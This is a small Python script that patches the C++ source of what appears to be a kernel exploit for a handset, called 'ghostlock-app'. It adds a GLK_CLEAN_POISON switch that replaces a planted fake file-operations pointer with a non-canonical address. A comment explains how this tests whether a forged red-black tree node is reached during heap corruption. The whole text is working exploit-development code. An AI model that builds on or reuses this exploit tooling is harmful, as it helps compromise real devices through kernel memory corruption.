p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()

old = """            const uint64_t clean_value =
                    static_cast<uint64_t>(session::g_exploit_session.heap.current.fake_fops);"""
new = """            /* GLK_CLEAN_POISON replaces the planted value with an unmapped,
             * non-canonical address.  The !tmp arm's second store is
             * child->__rb_parent_color = pc, i.e. a write to R, so if the chain
             * really walks this waiter the kernel faults (and the handset
             * reboots).  Surviving means the erase never touched our node --
             * a landing test that needs no readable target. */
            const uint64_t clean_value =
                    std::getenv("GLK_CLEAN_POISON") != nullptr
                        ? 0xdead000000001000ULL
                        : static_cast<uint64_t>(
                                  session::g_exploit_session.heap.current.fake_fops);"""
assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("added GLK_CLEAN_POISON")
